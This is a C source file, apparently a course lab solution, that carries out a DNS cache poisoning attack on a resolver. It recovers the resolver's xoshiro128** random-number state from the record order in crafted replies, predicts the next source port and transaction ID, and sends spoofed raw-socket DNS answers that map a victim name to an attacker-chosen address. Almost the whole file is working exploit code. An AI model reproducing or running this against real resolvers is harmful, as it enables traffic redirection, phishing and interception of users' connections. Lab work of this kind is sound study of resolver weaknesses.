#define _DEFAULT_SOURCE

#include <arpa/inet.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>
#include <errno.h>


#define PACKET_SIZE   1500
#define DNS_MAX_NAME  255
#define MAX_PACKET    4096

#define NS_IP         "192.168.1.205"
#define RESOLVER_IP   "192.168.1.203"
#define ANSWER_IP     "192.168.1.66"
#define NS_PORT       53
#define RESOLVER_PORT 53
#define ANSWER_TTL    300

#define MAX_RECORDS   64
#define RR_COUNT      24
#define QUERY_TIMEOUT 2
#define PORT_MIN      32768
#define PORT_MAX      60999
#define SPOOF_BURST   2
#define SPOOF_DELAY_US 20000
#define MAX_ATTEMPTS  6
#define WARMUP_NAME   "warmup.attacker.cybercourse.example.com"

struct a_record { uint32_t addr; };

static uint32_t rotl32(uint32_t x, int k) { return (x << k) | (x >> (32 - k)); }
static uint32_t rotr32(uint32_t x, int k) { return (x >> k) | (x << (32 - k)); }

static int read_dns_name(const unsigned char *buf, size_t len,
                         size_t *off, char *out, size_t cap) {
    size_t p = *off;
    size_t out_len = 0;
    int jumped = 0;
    size_t safety = 0;
    while (p < len) {
        if (++safety > 128) return -1;
        unsigned int n = buf[p];
        if (n == 0) {
            if (!jumped) *off = p + 1;
            if (out_len < cap) out[out_len] = '\0';
            return 0;
        }
        if ((n & 0xc0U) == 0xc0U) {
            if (p + 1 >= len) return -1;
            size_t target = ((size_t)(n & 0x3fU) << 8) | buf[p + 1];
            if (target >= len) return -1;
            if (!jumped) *off = p + 2;
            p = target;
            jumped = 1;
            continue;
        }
        if (n > 63 || p + 1 + n > len) return -1;
        if (out_len + (out_len ? 1 : 0) + n + 1 > cap) return -1;
        if (out_len) out[out_len++] = '.';
        for (unsigned int i = 0; i < n; i++) out[out_len++] = (char)buf[p + 1 + i];
        p += 1 + n;
    }
    return -1;
}

static int build_query(unsigned char *q, size_t cap, uint16_t id,
                       const char *name, uint16_t qtype) {
    if (cap < 12 + 1 + 4) return -1;
    memset(q, 0, cap);
    q[0] = (unsigned char)(id >> 8);
    q[1] = (unsigned char)(id & 0xff);
    q[2] = 0x01; q[3] = 0x00;
    q[4] = 0x00; q[5] = 0x01;
    size_t p = 12;
    const char *label = name;
    while (*label) {
        const char *dot = strchr(label, '.');
        size_t llen = dot ? (size_t)(dot - label) : strlen(label);
        if (llen == 0 || llen > 63) return -1;
        if (p + 1 + llen + 1 + 4 > cap) return -1;
        q[p++] = (unsigned char)llen;
        memcpy(q + p, label, llen); p += llen;
        if (!dot) break;
        label = dot + 1;
    }
    if (p + 5 > cap) return -1;
    q[p++] = 0;
    q[p++] = (unsigned char)(qtype >> 8);
    q[p++] = (unsigned char)(qtype & 0xff);
    q[p++] = 0x00; q[p++] = 0x01;
    return (int)p;
}

static int parse_a_records(const unsigned char *buf, size_t len,
                           struct a_record *out, int *count) {
    if (len < 12) return -1;
    uint16_t qd = (uint16_t)((buf[4] << 8) | buf[5]);
    uint16_t an = (uint16_t)((buf[6] << 8) | buf[7]);
    size_t off = 12;
    for (uint16_t i = 0; i < qd; i++) {
        char dummy[256];
        if (read_dns_name(buf, len, &off, dummy, sizeof(dummy)) != 0) return -1;
        if (off + 4 > len) return -1;
        off += 4;
    }
    int n = 0;
    for (uint16_t i = 0; i < an && n < MAX_RECORDS; i++) {
        char rname[256];
        if (read_dns_name(buf, len, &off, rname, sizeof(rname)) != 0) return -1;
        if (off + 10 > len) return -1;
        uint16_t type  = (uint16_t)((buf[off] << 8) | buf[off + 1]);
        uint16_t cls   = (uint16_t)((buf[off + 2] << 8) | buf[off + 3]);
        uint16_t rdlen = (uint16_t)((buf[off + 8] << 8) | buf[off + 9]);
        off += 10;
        if (off + rdlen > len) return -1;
        if (type == 1 && cls == 1 && rdlen == 4) {
            out[n].addr = ((uint32_t)buf[off] << 24) |
                          ((uint32_t)buf[off + 1] << 16) |
                          ((uint32_t)buf[off + 2] << 8) |
                           (uint32_t)buf[off + 3];
            n++;
        }
        off += rdlen;
    }
    *count = n;
    return 0;
}

static int validate_permutation(const int *perm, int n) {
    if (n != RR_COUNT) return -1;
    unsigned char seen[RR_COUNT];
    memset(seen, 0, sizeof(seen));
    for (int i = 0; i < n; i++) {
        if (perm[i] < 0 || perm[i] >= n) return -1;
        if (seen[perm[i]]) return -1;
        seen[perm[i]] = 1;
    }
    for (int i = 0; i < n; i++) if (!seen[i]) return -1;
    return 0;
}


static int permutation_to_rmods(const int *perm, int n, uint32_t *r_mods) {
    if (n < 0 || n > RR_COUNT) return -1;   /* r_mods only has RR_COUNT slots */
    int *cur = malloc((size_t)n * sizeof(int));
    if (!cur) return -1;
    for (int i = 0; i < n; i++) cur[i] = i;
    for (int i = 0; i < n; i++) {
        int k =-1;
        for (int j = i; j<n; j++) {
            if (cur[j] == perm[i])
             { k = j;
               break; }
        }
        if (k < 0) {free(cur); return -1; }
        r_mods[i] = (uint32_t)(k -i);
        int tmp = cur[i]; cur[i] = cur[k]; cur[k] = tmp;
    }
    free(cur);
    return 0;
}

static uint64_t crt(const uint32_t *a, const uint64_t *m, int k) {
    uint64_t M = 1;
    for (int i = 0; i < k; i++) M *= m[i];
    uint64_t x = 0;
    for (int i = 0; i < k; i++) {
        uint64_t Mi = M / m[i];
        int64_t t = 0, newt = 1;
        uint64_t r = m[i], newr = Mi % m[i];
        while (newr != 0) {
            uint64_t q = r / newr;
            int64_t tmp = t - (int64_t)q * newt;
            t = newt; newt = tmp;
            uint64_t tmpr = r - q * newr;
            r = newr; newr = tmpr;
        }
        if (t < 0) t += (int64_t)m[i];
        x += (uint64_t)a[i] * Mi * (uint64_t)t;
    }
    return x % M;
}

static int recover_r(const uint32_t *r_mods, int n, uint32_t *out_r) {
    static const uint64_t primes[] = {2, 3, 5, 7, 11, 13, 17, 19, 23};
    static const int exps[]        = {4, 2, 1, 1,  1,  1,  1,  1,  1};
    uint64_t mods[9]; uint32_t vals[9];
    int k = 0; uint64_t prod = 1;
    for (int pi = 0; pi < 9; pi++) {
        uint64_t pp = 1;
        for (int e = 0; e < exps[pi]; e++) pp *= primes[pi];
        if (pp > (uint64_t)n) break;
        int found = 0;
        for (int i = 0; i < n; i++) {
            uint64_t m = (uint64_t)(n - i);
            if (m % pp == 0) {
                vals[k] = r_mods[i] % (uint32_t)pp;
                mods[k] = pp; k++; prod *= pp;
                found = 1; break;
            }
        }
        if (!found) break;
        if (prod >= 0x100000000ULL) break;
    }
    if (prod < 0x100000000ULL) return -1;
    *out_r = (uint32_t)(crt(vals, mods, k) & 0xffffffffU);
    return 0;
}

static uint32_t output_to_s0(uint32_t output) {
    const uint32_t inv9 = 0x38E38E39U;
    const uint32_t inv5 = 0xCCCCCCCDU;
    uint32_t x = output * inv9;
    x = rotr32(x, 7);
    x = x * inv5;
    return x;
}

static void recover_state(const uint32_t *outputs, uint32_t *state) {
    uint32_t s0[4], s3[4], s1[4];
    for (int i = 0; i < 4; i++) s0[i] = output_to_s0(outputs[i]);
    for (int t = 0; t < 3; t++) s3[t + 1] = rotl32(s0[t] ^ s0[t + 1], 11);
    for (int t = 1; t <= 2; t++) s1[t] = s3[t] ^ rotr32(s3[t + 1], 11);
    uint32_t s2 = s1[1] ^ s1[2] ^ s0[1];
    state[0] = s0[1];
    state[1] = s1[1];
    state[2] = s2;
    state[3] = s3[1];
}

static uint32_t xoshiro_next(uint32_t *s) {
    uint32_t result = rotl32(s[0] * 5, 7) * 9;
    uint32_t t = s[1] << 9;
    s[2] ^= s[0]; s[3] ^= s[1];
    s[1] ^= s[2]; s[0] ^= s[3];
    s[2] ^= t;
    s[3] = rotl32(s[3], 11);
    return result;
}


static uint16_t checksum(const void *data, size_t len) {
    const uint8_t *p = (const uint8_t *)data;
    uint32_t sum = 0;
    while (len > 1) {
        uint16_t w;
        memcpy(&w, p, 2);
        sum += w;
        p += 2;
        len -= 2;
    }
    if (len == 1) {
        uint16_t w = (uint16_t)p[0];
        sum += w;
    }
    while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
    return (uint16_t)(~sum);
}

static int encode_qname(uint8_t *out, size_t capacity,
                        const char *name, size_t *out_len) {
    if (!name || !*name) {
        return -1;
    }

    size_t pos = 0;
    const char *label = name;

    while (*label) {
        const char *dot = strchr(label, '.');
        size_t len = dot ? (size_t)(dot - label) : strlen(label);

        if (len == 0 || len > 63) {
            return -1;
        }

        if (pos + 1 + len + 1 > capacity ||
            pos + 1 + len + 1 > DNS_MAX_NAME) {
            return -1;
        }

        out[pos++] = (uint8_t)len;
        memcpy(out + pos, label, len);
        pos += len;

        if (!dot) {
            break;
        }

        label = dot + 1;

        if (!*label) {
            break;
        }
    }

    if (pos + 1 > capacity || pos + 1 > DNS_MAX_NAME) {
        return -1;
    }

    out[pos++] = 0x00;
    *out_len = pos;
    return 0;
}

static void write_u16(uint8_t *buf, size_t *pos, uint16_t value) {
    buf[(*pos)++] = (uint8_t)(value >> 8);
    buf[(*pos)++] = (uint8_t)(value & 0xff);
}

static void write_u32(uint8_t *buf, size_t *pos, uint32_t value) {
    buf[(*pos)++] = (uint8_t)(value >> 24);
    buf[(*pos)++] = (uint8_t)(value >> 16);
    buf[(*pos)++] = (uint8_t)(value >> 8);
    buf[(*pos)++] = (uint8_t)(value & 0xff);
}

int send_dns_response(uint16_t txid,
                      uint16_t src_port,
                      const char *name,
                      uint16_t qtype, int fd, const struct sockaddr_in *srv) {
    if (!name || qtype != 1 || src_port == 0) {
        errno = EINVAL;
        return -1;
    }

    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("socket");
        return -1;
    }

    int one = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("setsockopt");
        close(sock);
        return -1;
    }

    union {
        uint32_t alignment;
        uint8_t bytes[PACKET_SIZE];
    } storage;

    uint8_t *packet = storage.bytes;
    memset(packet, 0, sizeof(storage.bytes));

    struct iphdr *ip   = (struct iphdr *)packet;
    struct udphdr *udp = (struct udphdr *)(packet + sizeof(struct iphdr));
    uint8_t *dns       = packet + sizeof(struct iphdr) + sizeof(struct udphdr);

    const size_t max_dns_capacity =
        PACKET_SIZE - sizeof(struct iphdr) - sizeof(struct udphdr);

    uint16_t ip_id = (uint16_t)getpid();
    if (ip_id == 0) {
        ip_id = 1;
    }

    ip->version  = 4;
    ip->ihl      = 5;
    ip->tos      = 0;
    ip->id       = htons(ip_id);
    ip->frag_off = htons(0);
    ip->ttl      = 64;
    ip->protocol = IPPROTO_UDP;

    if (inet_pton(AF_INET, NS_IP, &ip->saddr) != 1 ||
        inet_pton(AF_INET, RESOLVER_IP, &ip->daddr) != 1) {
        perror("inet_pton");
        close(sock);
        return -1;
    }

    size_t dns_pos = 0;

    write_u16(dns, &dns_pos, txid);
    write_u16(dns, &dns_pos, 0x8400);
    write_u16(dns, &dns_pos, 1);
    write_u16(dns, &dns_pos, 1);
    write_u16(dns, &dns_pos, 0);
    write_u16(dns, &dns_pos, 0);

    size_t qname_len = 0;
    if (encode_qname(dns + dns_pos, max_dns_capacity - dns_pos,
                     name, &qname_len) < 0) {
        fprintf(stderr, "Invalid domain name\n");
        close(sock);
        return -1;
    }
    dns_pos += qname_len;

    if (dns_pos + 20 > max_dns_capacity) {
        errno = EMSGSIZE;
        close(sock);
        return -1;
    }

    write_u16(dns, &dns_pos, qtype);
    write_u16(dns, &dns_pos, 1);

    dns[dns_pos++] = 0xC0;
    dns[dns_pos++] = 0x0C;

    write_u16(dns, &dns_pos, 1);
    write_u16(dns, &dns_pos, 1);
    write_u32(dns, &dns_pos, ANSWER_TTL);
    write_u16(dns, &dns_pos, 4);

    if (inet_pton(AF_INET, ANSWER_IP, dns + dns_pos) != 1) {
        perror("inet_pton");
        close(sock);
        return -1;
    }
    dns_pos += 4;

    size_t udp_len = sizeof(struct udphdr) + dns_pos;

    udp->source = htons(NS_PORT);
    udp->dest   = htons(src_port);
    udp->len    = htons((uint16_t)udp_len);
    udp->check  = 0;

    uint8_t csum_buf[12 + PACKET_SIZE];
    memset(csum_buf, 0, sizeof(csum_buf));

    memcpy(csum_buf, &ip->saddr, 4);
    memcpy(csum_buf + 4, &ip->daddr, 4);
    csum_buf[8] = 0;
    csum_buf[9] = IPPROTO_UDP;

    uint16_t net_udp_len = htons((uint16_t)udp_len);
    memcpy(csum_buf + 10, &net_udp_len, 2);

    memcpy(csum_buf + 12, udp, udp_len);

    udp->check = checksum(csum_buf, 12 + udp_len);
    if (udp->check == 0) {
        udp->check = 0xFFFF;
    }

    size_t ip_len = sizeof(struct iphdr);
    ip->tot_len = htons((uint16_t)(ip_len + udp_len));
    ip->check   = 0;
    ip->check   = checksum(ip, ip_len);

    unsigned char query[512];
    int query_len = build_query(query, sizeof(query), 1234, name, 1);
    if (query_len < 0) {
        fprintf(stderr, "send_dns_response: build_query failed\n");
        close(sock);
        return -1;
    }
    if (sendto(fd, query, (size_t)query_len, 0,
               (const struct sockaddr *)srv, sizeof(*srv)) < 0) {
        perror("send_dns_response: trigger query");
        close(sock);
        return -1;
    }

    usleep(SPOOF_DELAY_US);

    struct sockaddr_in dest;
    memset(&dest, 0, sizeof(dest));
    dest.sin_family      = AF_INET;
    dest.sin_addr.s_addr = ip->daddr;

    for (int i = 0; i < SPOOF_BURST; i++) {
        ssize_t sent = sendto(sock, packet, ip_len + udp_len, 0,
                              (struct sockaddr *)&dest, sizeof(dest));
        if (sent < 0) {
            perror("sendto");
            close(sock);
            return -1;
        }
    }
    close(sock);
    return 0;
}

static int query_once(int fd, const struct sockaddr_in *srv,
                      const char *name, uint16_t qtype,
                      unsigned char *resp, size_t *resp_len,
                      uint16_t *out_id) {
    unsigned char query[512];
    uint16_t id = (uint16_t)(rand() & 0xffff);
    int qlen = build_query(query, sizeof(query), id, name, qtype);
    if (qlen < 0) {
        fprintf(stderr, "query_once: build_query failed for %s\n", name);
        return -1;
    }
    if (sendto(fd, query, (size_t)qlen, 0,
               (const struct sockaddr *)srv, sizeof(*srv)) < 0) {
        perror("query_once: sendto");
        return -1;
    }
    struct sockaddr_in peer;
    socklen_t peer_len = sizeof(peer);
    ssize_t got = recvfrom(fd, resp, MAX_PACKET, 0,
                           (struct sockaddr *)&peer, &peer_len);
    if (got < 0) {
        if (errno == EAGAIN || errno == EWOULDBLOCK)
            fprintf(stderr, "query_once: timed out waiting for %s\n", name);
        else
            perror("query_once: recvfrom");
        return -1;
    }
    if (got < 12) {
        fprintf(stderr, "query_once: response too short (%zd bytes)\n", got);
        return -1;
    }

    if (peer.sin_family != AF_INET ||
        peer.sin_addr.s_addr != srv->sin_addr.s_addr ||
        peer.sin_port != srv->sin_port) {
        fprintf(stderr, "query_once: reply from unexpected source\n");
        return -1;
    }

    uint16_t rid = (uint16_t)((resp[0] << 8) | resp[1]);
    if (rid != id) {
        fprintf(stderr, "query_once: TXID mismatch (got 0x%04x, want 0x%04x)\n",
                (unsigned)rid, (unsigned)id);
        return -1;
    }
    if ((resp[2] & 0x80U) == 0 ||
        (resp[2] & 0x78U) != 0 ||
        (resp[3] & 0x0fU) != 0 ||
        (resp[2] & 0x02U) != 0) {
        fprintf(stderr, "query_once: unexpected DNS flags/rcode\n");
        return -1;
    }

    uint16_t qd = (uint16_t)((resp[4] << 8) | resp[5]);
    if (qd != 1) {
        fprintf(stderr, "query_once: question count %u, expected 1\n", (unsigned)qd);
        return -1;
    }

    size_t off = 12;
    char echoed[256];
    if (read_dns_name(resp, (size_t)got, &off, echoed, sizeof(echoed)) != 0) {
        fprintf(stderr, "query_once: malformed question name\n");
        return -1;
    }
    if (strcasecmp(echoed, name) != 0) {
        fprintf(stderr, "query_once: echoed name does not match query\n");
        return -1;
    }
    if (off + 4 > (size_t)got) {
        fprintf(stderr, "query_once: truncated question section\n");
        return -1;
    }
    uint16_t rtype  = (uint16_t)((resp[off] << 8) | resp[off + 1]);
    uint16_t rclass = (uint16_t)((resp[off + 2] << 8) | resp[off + 3]);
    if (rtype != qtype || rclass != 1) {
        fprintf(stderr, "query_once: question type/class mismatch\n");
        return -1;
    }

    *resp_len = (size_t)got;
    *out_id = id;
    return 0;
}

static int warmup_iteration(int fd, const struct sockaddr_in *srv,
                            uint32_t *out_r) {
    unsigned char resp[MAX_PACKET];
    size_t rlen = 0;
    uint16_t qid = 0;
    if (query_once(fd, srv, WARMUP_NAME, 1, resp, &rlen, &qid) != 0) return -1;

    struct a_record recs[MAX_RECORDS];
    int cnt = 0;
    if (parse_a_records(resp, rlen, recs, &cnt) != 0) return -1;
    if (cnt != RR_COUNT) return -1;

    int perm[RR_COUNT];
    for (int i = 0; i < cnt; i++) {
        uint32_t a = recs[i].addr;
        if (((a >> 16) & 0xffffU) != 0x0a00U) return -1;
        perm[i] = (int)(a & 0xffU);
    }
    if (validate_permutation(perm, cnt) != 0) return -1;

    uint32_t r_mods[RR_COUNT];
    if (permutation_to_rmods(perm, cnt, r_mods) != 0) return -1;
    return recover_r(r_mods, cnt, out_r);
}

static int run_attack_round(int fd, const struct sockaddr_in *srv,
                            const char *victim) {
    uint32_t outputs[4];
    for (int q = 0; q < 4; q++) {
        if (warmup_iteration(fd, srv, &outputs[q]) != 0) return -1;
    }

    uint32_t st[4];
    recover_state(outputs, st);

    for (int i = 0; i < 3; i++) (void)xoshiro_next(st);
    uint32_t expected = xoshiro_next(st);

    uint32_t actual = 0;
    if (warmup_iteration(fd, srv, &actual) != 0) return -1;
    if (actual != expected) return -1;

    uint32_t st_pred[4];
    memcpy(st_pred, st, sizeof(st_pred));

    uint32_t port_r = xoshiro_next(st_pred);
    uint32_t range  = PORT_MAX - PORT_MIN + 1;
    uint64_t prod64 = (uint64_t)port_r * (uint64_t)range;
    uint16_t predicted_port = (uint16_t)(PORT_MIN + (uint32_t)(prod64 >> 32));
    uint16_t predicted_txid = (uint16_t)(xoshiro_next(st_pred) & 0xffffU);

    if (send_dns_response(predicted_txid, predicted_port, victim, 1, fd, srv) != 0)
        return -1;

    return 0;
}

int main(void) {
    const char *tz = getenv("TARGET_ZONE");
    const char *tl = getenv("TARGET_LABEL");
    if (!tz || !tl) {
        fprintf(stderr, "ERROR: TARGET_ZONE / TARGET_LABEL missing\n");
        return 1;
    }
    if (strlen(tz) == 0 || strlen(tl) == 0) {
        fprintf(stderr, "ERROR: TARGET_ZONE / TARGET_LABEL empty\n");
        return 1;
    }
    if (strlen(tz) > 100 || strlen(tl) > 100) {
        fprintf(stderr, "ERROR: env value too long\n");
        return 1;
    }

    char victim[256];
    int vn = snprintf(victim, sizeof(victim),
                      "%s.%s.cybercourse.example.com", tl, tz);
    if (vn < 0 || (size_t)vn >= sizeof(victim)) {
        fprintf(stderr, "ERROR: victim name too long\n");
        return 1;
    }

    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) { fprintf(stderr, "ERROR: socket failed\n"); return 1; }
    struct timeval tv = { QUERY_TIMEOUT, 0 };
    if (setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv)) < 0) {
        fprintf(stderr, "ERROR: setsockopt failed\n");
        close(fd); return 1;
    }

    struct sockaddr_in srv;
    memset(&srv, 0, sizeof(srv));
    srv.sin_family = AF_INET;
    srv.sin_port = htons(RESOLVER_PORT);
    if (inet_pton(AF_INET, RESOLVER_IP, &srv.sin_addr) != 1) {
        fprintf(stderr, "ERROR: inet_pton failed\n");
        close(fd); return 1;
    }
    char zone_name[256];

    int zn = snprintf(zone_name, sizeof(zone_name),
                    "%s.cybercourse.example.com", tz);

    if (zn < 0 || (size_t)zn >= sizeof(zone_name)) {
        fprintf(stderr, "ERROR: zone name too long\n");
        close(fd);
        return 1;
    }

    unsigned char ns_resp[MAX_PACKET];
    size_t ns_resp_len = 0;
    uint16_t ns_qid = 0;

    if (query_once(fd, &srv, zone_name, 2,
                ns_resp, &ns_resp_len, &ns_qid) != 0) {
        fprintf(stderr, "ERROR: NS preparation failed\n");
        close(fd);
        return 1;
    }


    int fired = 0;
    for (int attempt = 0; attempt < MAX_ATTEMPTS; attempt++) {
        if (run_attack_round(fd, &srv, victim) == 0) {
            fired = 1;
            break;
        }
    }

    close(fd);
    if (!fired) {
        fprintf(stderr, "ERROR: all %d attempts failed to synchronise\n", MAX_ATTEMPTS);
        return 1;
    }
    return 0;
}
